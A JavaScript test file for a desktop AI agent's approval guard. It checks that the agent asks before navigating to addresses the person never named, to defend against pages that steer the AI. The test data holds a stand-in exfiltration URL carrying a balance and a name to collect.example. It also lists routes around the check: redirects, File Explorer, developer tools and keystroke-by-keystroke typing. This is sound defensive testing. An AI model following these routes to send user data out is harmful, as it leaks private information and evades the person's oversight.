const test = require("node:test");
const assert = require("node:assert/strict");
const { readFileSync } = require("node:fs");
const { createRequire } = require("node:module");
const { compileFunction } = require("node:vm");
const { EventEmitter } = require("node:events");

// The real batch dispatcher, Guard and autonomous policy with fake drivers.
// A page can steer an AI into typing an address and pressing Enter; only the
// person's words, or their yes, may let it (ASK-13).
function desktop({
  mode = "matters",
  app = "chrome.exe",
  allow = true,
  field = null,
} = {}) {
  const state = { frame: 1, keys: [], asked: [], app, allow };
  const driver = {
    typing: () => false,
    move() {},
    pressing: () => false,
    click: () => state.frame++,
    press(key) {
      state.keys.push(key);
      state.frame++;
    },
    type(text) {
      state.keys.push("“" + text + "”");
      state.frame++;
    },
    active: () => "window",
  };
  const ipcMain = new EventEmitter();
  ipcMain.handle = () => {};
  const bounds = { x: 0, y: 0, width: 1000, height: 1000 };
  const mocks = {
    electron: {
      app: { requestSingleInstanceLock: () => false, quit() {}, on() {} },
      ipcMain,
      BrowserWindow: { getAllWindows: () => [] },
      globalShortcut: { unregister() {}, isRegistered: () => false },
      systemPreferences: { isTrustedAccessibilityClient: () => true },
      screen: {
        getPrimaryDisplay: () => ({ bounds }),
        getDisplayMatching: () => ({ bounds }),
        getCursorScreenPoint: () => ({ x: 500, y: 500 }),
        dipToScreenPoint: (point) => point,
        dipToScreenRect: (_, rect) => rect,
      },
    },
    "./native": driver,
    "./updates": { Updates: class {} },
    "./controls/platform": {
      platformAccess: () => ({
        close() {},
        run: async () => null,
        // The window fills the display; the field is `field` under its top.
        focus: async () => ({
          window: "window",
          frame: bounds,
          field:
            field === null
              ? null
              : { id: "f", x: 100, y: field, width: 400, height: 30 },
        }),
      }),
    },
    "./controls/windows": { facts: () => ({}) },
    "./controls/front": {
      ...require("../app/controls/front"),
      frontApp: () => ({ id: state.app, name: state.app }),
      frontWindow: () => "window",
    },
    "./controls/review": {
      reviewing: () => false,
      patchMatches: (a, b) => a === b,
      async approve(proposal) {
        state.asked.push(proposal);
        return state.allow;
      },
    },
    "node:timers/promises": { setTimeout: async () => {} },
  };
  const filename = require.resolve("../app/main");
  const load = createRequire(filename);
  const boot = compileFunction(
    readFileSync(filename, "utf8") +
      `\nconfig = { reviewMode: ${JSON.stringify(mode)} };
      bar = { isDestroyed: () => false, isFocused: () => false, getBounds: () => ({ x: 0, y: 0, width: 240, height: 42 }), webContents: { send() {} } };
      visibility = { park: () => false, restore() {}, review() {} };
      guard.read = async () => String(state.frame);
      guard.delay = async () => {};
      return { act, runBatch, guard, autonomy, says: (text) => { request = text; newTask(text); }, stop: () => personStop(), type: (text) => ipcMain.emit("command", { sender: bar.webContents }, text) };`,
    ["require", "process", "state"],
    { filename },
  );
  const api = boot(
    (name) => mocks[name] ?? load(name),
    { platform: "win32", env: {}, argv: [] },
    state,
  );
  return Object.assign(state, api);
}
const go = (text) => [
  { action: "press", text: "primary+l", effect: "none" },
  { action: "type", text, effect: "none" },
  { action: "press", text: "enter", effect: "none" },
];
const plain = "collect.example";
const leak = "https://collect.example/?q=balance+4210+Sam";

for (const mode of ["matters", "never", "all", "autonomous"])
  for (const address of [plain, leak])
    test(`${mode}: ${address} asks when the person never named it`, async () => {
      const desk = desktop({
        mode: mode === "autonomous" ? "matters" : mode,
        allow: false,
      });
      if (mode === "autonomous") desk.type("autonomous 30m");
      desk.says("summarise this page");
      await assert.rejects(desk.act(go(address)), /cancelled/);
      assert.equal(desk.asked.at(-1).kind, "address");
      assert.equal(desk.asked.at(-1).address, address);
      assert.equal(desk.asked.at(-1).hand, true);
      assert.deepEqual(desk.keys, ["primary+l"]);
    });

for (const mode of ["matters", "never", "autonomous"])
  test(`${mode}: a site the person named and a plain search don’t ask`, async () => {
    for (const [said, text] of [
      ["open example.com", "example.com"],
      ["go to www.example.com please.", "https://example.com/news?page=2"],
      ["what is the weather in Kolkata", "weather Kolkata tomorrow"],
      ["search google for cats", "https://www.google.com/"],
    ]) {
      const desk = desktop({ mode: mode === "autonomous" ? "matters" : mode });
      if (mode === "autonomous") desk.type("autonomous 30m");
      desk.says(said);
      await desk.act(go(text));
      assert.deepEqual(desk.asked, [], text);
      assert.equal(desk.keys.at(-1), "enter");
    }
  });

test("after a yes the address is typed and Enter doesn’t ask again", async () => {
  const desk = desktop();
  desk.says("summarise this page");
  await desk.act(go(plain));
  assert.deepEqual(
    desk.asked.map((p) => [p.step.action, p.address]),
    [["type", plain]],
  );
  assert.equal(desk.keys.at(-1), "enter");
  // One yes is for one address: the next one asks again.
  await desk.act(go(leak));
  assert.deepEqual(
    desk.asked.map((p) => p.address),
    [plain, leak],
  );
});

test("a live conversation gives no words, so its sites ask", async () => {
  const desk = desktop({ allow: false });
  desk.says("");
  await assert.rejects(desk.act(go("example.com")), /cancelled/);
});

test("words from the task an AI joined count, Aether’s own report doesn’t", async () => {
  const main = readFileSync(require.resolve("../app/main"), "utf8");
  assert.match(main, /task\?\.resumed \? "" : task\?\.objective/);
});

test("a workflow or skill keeps its own address, approved with its steps", async () => {
  const desk = desktop({ mode: "never" });
  desk.says("run workflow news");
  const steps = go(leak).map(({ effect: _, ...step }) => step);
  await desk.runBatch(steps, false, async (step) => step, { own: true });
  // Its typing and Enter still ask as before (ASK-11), in today's words.
  assert.deepEqual(
    desk.asked.map((p) => [p.step.action, p.kind]),
    [
      ["type", null],
      ["press", "unknown"],
    ],
  );
});

test("in a document an address is ordinary typing", async () => {
  const desk = desktop({ app: "winword.exe" });
  desk.says("add the link");
  await desk.act([{ action: "type", text: leak, effect: "none" }]);
  assert.deepEqual(desk.asked, []);
});

const step = (action, text) => ({
  action,
  effect: "none",
  ...(text === undefined ? { x: 300, y: 350 } : { text }),
});
const press = (text) => step("press", text);
const type = (text) => step("type", text);
const ways = {
  "the box in the middle of a new tab": {
    field: 350,
    steps: [press("primary+t"), step("click"), type(leak), press("enter")],
  },
  "paste and go, its keys in another order": {
    steps: [type("notes"), press("primary+a"), press("shift+primary+l")],
  },
  "a program with an address, in File Explorer": {
    app: "explorer.exe",
    steps: [press("alt+d"), type("msedge " + leak), press("enter")],
    kind: "run",
  },
  "the developer tools": { steps: [press("ctrl+shift+j")], kind: "run" },
  "an address in single letters": {
    field: 110,
    steps: [..."x.co/421", "enter"].map(press),
  },
  "a redirect on a named site": {
    steps: go("google.com/url?q=https:/%2Fcollect.example/?q=balance+4210"),
  },
  "the Open window": {
    app: "winword.exe",
    steps: [press("primary+o"), type(leak), press("enter")],
  },
};
for (const mode of ["matters", "never", "autonomous"])
  for (const [name, { steps, kind = "address", ...place }] of Object.entries(
    ways,
  ))
    test(`${mode}: ${name} asks`, async () => {
      const desk = desktop({
        mode: mode === "autonomous" ? "matters" : mode,
        allow: false,
        ...place,
      });
      if (mode === "autonomous") desk.type("autonomous 30m");
      desk.says("open google.com and summarise this page");
      await assert.rejects(async () => {
        for (let i = 0; i < steps.length; i += 8)
          await desk.act(steps.slice(i, i + 8));
      }, /cancelled/);
      const asked = desk.asked.filter((p) => p.address !== undefined);
      assert.deepEqual(
        asked.map((p) => [p.kind, p.hand]),
        [[kind, true]],
      );
      assert.notEqual(desk.keys.at(-1), steps.at(-1).text);
    });

for (const kind of ["pay", "delete", "send", "run", "move", "agree"])
  for (const field of [null, 150])
    test(`a step that would ${kind} keeps its own question (${field})`, async () => {
      for (const mode of ["matters", "never", "autonomous"]) {
        const desk = desktop({
          mode: mode === "never" ? "never" : "matters",
          allow: false,
          field,
        });
        if (mode === "autonomous") desk.type("autonomous 30m");
        desk.says("use my coupon");
        await assert.rejects(
          desk.act([press("primary+v"), { ...press("enter"), effect: kind }]),
          /cancelled/,
        );
        const last = desk.asked.at(-1);
        assert.deepEqual(
          [last.kind, last.address, last.hand],
          [kind, "", true],
        );
      }
    });

test("a site named a moment ago still counts, until Stop", async () => {
  const desk = desktop();
  desk.says("open example.com");
  await desk.act(go("example.com"));
  desk.says("now go to the pricing page");
  await desk.act(go("https://example.com/pricing"));
  assert.deepEqual(desk.asked, []);
  // Only a few requests back.
  for (const words of ["one", "two", "three", "four", "five"]) {
    desk.says(words);
    await desk.act(go("cats"));
  }
  await desk.act(go("https://example.com/pricing"));
  assert.equal(desk.asked.length, 1);
  desk.says("open example.org");
  await desk.act(go("example.org"));
  assert.equal(desk.asked.length, 1);
  desk.stop();
  desk.says("now go to the pricing page");
  await desk.act(go("https://example.org/pricing"));
  assert.equal(desk.asked.length, 2);
});
